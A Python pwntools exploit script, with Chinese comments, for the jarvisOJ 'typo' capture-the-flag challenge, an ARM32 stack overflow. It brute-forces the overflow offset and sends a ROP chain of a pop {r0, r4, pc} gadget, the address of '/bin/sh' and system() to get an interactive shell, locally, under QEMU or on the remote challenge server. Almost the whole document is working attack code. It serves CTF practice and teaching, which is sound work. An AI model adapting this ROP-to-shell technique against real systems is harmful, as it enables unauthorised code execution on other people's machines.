#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
================================================================================
漏洞分析: jarvisOJ_typo
================================================================================

【漏洞概述】
这是一个ARM32架构的栈溢出漏洞题目。程序是一个静态链接的二进制，
实现了某种文本处理功能。由于静态链接，程序包含大量可用的gadgets。

【漏洞类型】
栈缓冲区溢出 - 输入处理未检查长度

【利用思路】
1. 发送初始换行绕过欢迎消息
2. 发送溢出payload覆盖返回地址
3. 构造ROP链调用system("/bin/sh")

【关键Gadgets】
- pop {r0, r4, pc} @ 0x00020904  用于控制r0参数
- /bin/sh 字符串 @ 0x0006c384   用于system参数
- system 调用 @ 0x000110B4      执行shell

【偏移计算】
通过cyclic pattern测试，偏移在112-114字节之间
由于程序可能有ASLR或其他随机因素，需要爆破

【调试方法】
- 本地调试: python solve.py d
- 远程攻击: python solve.py r
- QEMU模拟: qemu-arm -g 1234 ./typo

【Gadgets查找命令】
ROPgadget --binary ./typo --string /bin/sh
ROPgadget --binary ./typo --only "pop|ret" | grep r0

================================================================================
"""

from pwn import *
import sys

# context.log_level = "debug"

# ========================================
# 漏洞利用主循环
# ========================================
#
# 由于偏移可能存在变化，需要爆破尝试
# 偏移范围: 112-122字节

for i in range(112, 123):
    # 连接方式选择
    if sys.argv[1] == "l":
        # 本地直接运行
        io = process("./typo", timeout=2)
    elif sys.argv[1] == "d":
        # QEMU调试模式
        io = process(["qemu-arm", "-g", "1234", "./typo"])
    else:
        # 远程连接
        io = remote("pwn2.jarvisoj.com", 9888, timeout=2)

    # ========================================
    # Stage 1: 绕过欢迎消息
    # ========================================
    #
    # 程序启动时会显示欢迎消息，需要发送换行绕过

    io.sendafter("quit\n", "\n")
    io.recvline()

    # ========================================
    # Stage 2: 构造ROP链
    # ========================================
    #
    # ROP链结构:
    # [padding i字节] + [pop {r0, r4, pc}] + [/bin/sh] + [padding] + [system]
    #
    # 原理:
    # 1. 溢出覆盖返回地址为 pop {r0, r4, pc}
    # 2. pop r0 = /bin/sh地址
    # 3. pop r4 = 任意值(padding)
    # 4. pop pc = system地址
    # 5. 执行 system("/bin/sh") 获取shell

    # Gadgets地址
    pop_r0_r4_pc = 0x00020904  # pop {r0, r4, pc}
    binsh_addr = 0x0006c384    # "/bin/sh" 字符串地址
    system_addr = 0x000110B4   # system函数地址

    # 构造payload
    # 注意: pop {r0, r4, pc} 会从栈上弹出3个值
    # 所以需要: [/bin/sh地址] + [任意值(r4)] + [system地址]
    payload = b'a' * i                    # padding到返回地址
    payload += p32(pop_r0_r4_pc)          # pop {r0, r4, pc}
    payload += p32(binsh_addr) * 2        # r0 = /bin/sh, r4 = /bin/sh (任意)
    payload += p32(system_addr)           # pc = system

    success(f"Trying offset: {i}")
    io.sendlineafter("\n", payload)

    # ========================================
    # Stage 3: 验证shell
    # ========================================

    try:
        # 发送测试命令验证是否获得shell
        io.sendline(b"echo aaaa")
        io.recvuntil(b"aaaa", timeout=1)
    except EOFError:
        # 程序崩溃，偏移错误，尝试下一个
        io.close()
        continue
    else:
        # 成功获取shell
        io.interactive()
